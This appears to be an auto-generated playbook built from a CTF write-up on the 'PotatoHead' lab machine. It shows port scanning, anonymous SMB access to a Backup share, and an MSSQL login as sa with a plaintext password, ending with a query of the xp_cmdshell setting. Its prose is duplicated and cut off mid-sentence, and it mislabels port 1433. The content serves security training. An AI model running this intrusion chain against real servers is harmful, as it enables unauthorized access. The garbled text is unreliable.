# PotatoHead (user)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5714B11CC57C7F29`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/boot2root/PotatoHead (user)/RumbleInTheJungle/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/boot2root/PotatoHead%20(user)/RumbleInTheJungle/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

1. Find the SMB share Backup, connect to it without a password 2. Locate the inetpub.zip archive, extract it, and retrieve the database credentials 3. Connect to the MSSQL server as the sa user and utilize xp_cmdshell to execute commands on the machine 4. Read the flag

## Concept

1. Find the SMB share Backup, connect to it without a password 2. Locate the inetpub.zip archive, extract it, and retrieve the database credentials 3. Connect to the MSSQL server as the sa user and utilize xp_cmdshell to execute commands on the machine 4. Read the flag

## Objective

Reproduce the documented solution for PotatoHead (user) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Recon
- Recon (command 2)
- Port 445
- Port 445 (command 2)

## Tools

nmap, file, smbclient, crackmapexec

## Phases

### recon: Recon

We begin by scanning the target machine to identify open TCP ports.

```bash
└─$ nmap -v -p- -Pn {target_ip}
```

### recon: Recon (command 2)

We begin by scanning the target machine to identify open TCP ports.

```bash
Discovered open port 3389/tcp on {target_ip}
Discovered open port 139/tcp on {target_ip}
Discovered open port 445/tcp on {target_ip}
Discovered open port 80/tcp on {target_ip}
Discovered open port 135/tcp on {target_ip}
Discovered open port 49669/tcp on {target_ip}
Discovered open port 1433/tcp on {target_ip}
```

### analysis: Port 445

The SMB service was exposed, potentially with insecure configurations. Upon checking, we found that anonymous access to the shares is possible. Listing all shares on the machine revealed that the Backup share stands out as an unusual one, as it's not typically present by default. Visiting the share reveals a file named inetpub.zip. Downloading and extracting its contents appears to yield a backup of the inetpub directory on the target machine. This directory likely contains the configuration of

```bash
└─$ smbclient -N -L {target_ip}
```

**Expected:** revealed that the Backup share stands out as an unusual one, as it's not typically present by default.

### analysis: Port 445 (command 2)

The SMB service was exposed, potentially with insecure configurations. Upon checking, we found that anonymous access to the shares is possible. Listing all shares on the machine revealed that the Backup share stands out as an unusual one, as it's not typically present by default. Visiting the share reveals a file named inetpub.zip. Downloading and extracting its contents appears to yield a backup of the inetpub directory on the target machine. This directory likely contains the configuration of

```bash
Sharename       Type      Comment
    ---------       ----      -------
    ADMIN$          Disk      Remote Admin
    Backup          Disk      Backup Share
    C$              Disk      Default share
    E$              Disk      Default share
    IPC$            IPC       Remote IPC
```

**Expected:** revealed that the Backup share stands out as an unusual one, as it's not typically present by default.

### analysis: Port 445 (command 3)

The SMB service was exposed, potentially with insecure configurations. Upon checking, we found that anonymous access to the shares is possible. Listing all shares on the machine revealed that the Backup share stands out as an unusual one, as it's not typically present by default. Visiting the share reveals a file named inetpub.zip. Downloading and extracting its contents appears to yield a backup of the inetpub directory on the target machine. This directory likely contains the configuration of

```bash
└─$ smbclient -N //{target_ip}/backup

Try "help" to get a list of possible commands.
smb: \> dir
  $RECYCLE.BIN                      DHS        0  Mon Aug  4 11:30:22 2025
  inetpub.zip                         A 30882467  Fri Nov  7 12:04:46 2025
  System Volume Information         DHS        0  Tue Aug  5 11:42:00 2025

smb: \> get inetpub.zip
```

**Expected:** revealed that the Backup share stands out as an unusual one, as it's not typically present by default.

### analysis: Port 1443

Connecting to the machine with the credentials we found worked! Fortunately, we're connecting as the sa (system administrator) user, which should grant us administrative rights over the service. Since this account is typically disabled by default, this seems like an opportunity worth exploring. To confirm that this isn't a red herring, we can verify our permissions. Checking the sysadmin group confirms that we're indeed an administrator. To execute system-level commands using MSSQL, we can lever

```bash
└─$ nxc mssql {target_ip} -u sa -p RLFXT0PpAtk2IAyB1xKnuaFaqDX --local-auth
MSSQL       {target_ip}    1433   POTATOHEAD       [*] Windows Server 2022 Build 20348 (name:POTATOHEAD) (domain:PotatoHead)
MSSQL       {target_ip}    1433   POTATOHEAD       [+] POTATOHEAD\sa:RLFXT0PpAtk2IAyB1xKnuaFaqDX (Pwn3d!)
```

### analysis: Port 1443 (command 2)

Connecting to the machine with the credentials we found worked! Fortunately, we're connecting as the sa (system administrator) user, which should grant us administrative rights over the service. Since this account is typically disabled by default, this seems like an opportunity worth exploring. To confirm that this isn't a red herring, we can verify our permissions. Checking the sysadmin group confirms that we're indeed an administrator. To execute system-level commands using MSSQL, we can lever

```bash
└─$ nxc mssql {target_ip} -u sa -p RLFXT0PpAtk2IAyB1xKnuaFaqDX --local-auth -q "SELECT name,type_desc,is_disabled, create_date FROM master.sys.server_principals WHERE IS_SRVROLEMEMBER ('sysadmin',name) = 1;"
MSSQL       {target_ip}    1433   POTATOHEAD       [*] Windows Server 2022 Build 20348 (name:POTATOHEAD) (domain:PotatoHead)
MSSQL       {target_ip}    1433   POTATOHEAD       [+] POTATOHEAD\sa:RLFXT0PpAtk2IAyB1xKnuaFaqDX (Pwn3d!)
MSSQL       {target_ip}    1433   POTATOHEAD       name:sa
MSSQL       {target_ip}    1433   POTATOHEAD       type_desc:SQL_LOGIN
MSSQL       {target_ip}    1433   POTATOHEAD       is_disabled:0
MSSQL       {target_ip}    1433   POTATOHEAD       create_date:2003-04-08 09:10:35
```

### analysis: Port 1443 (command 3)

Connecting to the machine with the credentials we found worked! Fortunately, we're connecting as the sa (system administrator) user, which should grant us administrative rights over the service. Since this account is typically disabled by default, this seems like an opportunity worth exploring. To confirm that this isn't a red herring, we can verify our permissions. Checking the sysadmin group confirms that we're indeed an administrator. To execute system-level commands using MSSQL, we can lever

```bash
└─$ nxc mssql {target_ip} -u sa -p RLFXT0PpAtk2IAyB1xKnuaFaqDX --local-auth -q "EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell';"
MSSQL       {target_ip}    1433   POTATOHEAD       [*] Windows Server 2022 Build 20348 (name:POTATOHEAD) (domain:PotatoHead)
MSSQL       {target_ip}    1433   POTATOHEAD       [+] POTATOHEAD\sa:RLFXT0PpAtk2IAyB1xKnuaFaqDX (Pwn3d!)
MSSQL       {target_ip}    1433   POTATOHEAD       name:xp_cmdshell
MSSQL       {target_ip}    1433   POTATOHEAD       minimum:0
MSSQL       {target_ip}    1433   POTATOHEAD       maximum:1
MSSQL       {target_ip}    1433   POTATOHEAD       config_value:0
MSSQL       {target_ip}    1433   POTATOHEAD       run_value:0
```

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/boot2root/PotatoHead (user)/RumbleInTheJungle/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/boot2root/PotatoHead%20(user)/RumbleInTheJungle/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
